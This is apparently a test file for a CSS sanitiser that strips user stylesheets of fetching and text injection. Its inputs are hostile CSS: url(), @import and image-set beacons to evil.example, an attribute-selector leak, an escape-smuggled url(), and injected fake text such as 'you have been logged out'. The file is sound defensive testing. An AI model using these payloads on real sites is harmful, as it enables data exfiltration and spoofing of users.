/**
 * The owner stylesheet policy, on the escape attempts it exists to stop. Scoping and clipping are
 * the frame's job and are checked in a real browser by `bun run browse`.
 */
import { expect, test } from "bun:test";
import { sanitise } from "../src/owner-css.ts";


test("plain styling, tokens, nesting and the allowed at-rules survive unchanged", () => {
  const css = `:host { --accent: #c33; font-family: "Comic Neue", cursive }
.item { color: var(--accent); padding: 4px 8px; & .byline { opacity: .7 } }
@media (max-width: 600px) { .space-aside { display: none } }
@keyframes glow { from { opacity: 0 } to { opacity: 1 } }
.grid { grid-template-areas: "a b" }
.x::before { content: "" }`;
  const out = sanitise(css);
  expect(out.dropped).toEqual([]);
  expect(out.css).toBe(css);
});

test("nothing can be fetched: imports, fonts and every URL-taking function are dropped", () => {
  const out = sanitise(`@import "https://evil.example/x.css";
@font-face { font-family: x; src: url(https://evil.example/f.woff) }
.a { color: red; background: url(https://evil.example/beacon?a) }
.b[value^="a"] { background-image: image-set("https://evil.example/a" 1x) }
.c { border-image: cross-fade(url(x), red) ; cursor: url(x), auto }
.d { --leak: url(https://evil.example/v) }
.e { mask: paint(worklet) }`);
  expect(out.css).not.toMatch(/evil|url|image-set|paint|@import|@font-face/);
  expect(out.css).toContain("color: red");
  expect(out.dropped.length).toBe(8);
});

test("escapes can't smuggle a URL past the check", () => {
  const out = sanitise(`.a { background: \\75 rl(https://evil.example/x) } .b { color: blue }`);
  expect(out.css).not.toContain("evil");
  expect(out.css).toContain("color: blue");
});

test("no words can be added to someone else's page", () => {
  const out = sanitise(`.byline-name::after { content: "admin ✓" }
.item { quotes: "«" "»" } .list { list-style-type: "★ " }
.p { --say: "you have been logged out"; hyphenate-character: "x" } .p::after { content: var(--say) } .q { list-style-type: var(--say) }
.n::before { content: attr(data-id) }`);
  expect(out.css).not.toMatch(/admin|★|«|attr|content: var|list-style-type|hyphenate/);
  // A string may sit in a custom property (a font token needs one), but nothing that draws text can use it.
  expect(out.css).toContain("--say");
});

test("unknown at-rules and broken declarations are dropped, the rest kept", () => {
  const out = sanitise(`@namespace svg url(x); @page { margin: 0 } .a { color: ; width: 3px } .b { color: green }`);
  expect(out.css).toContain("width: 3px");
  expect(out.css).toContain("color: green");
  expect(out.css).not.toMatch(/@namespace|@page/);
});
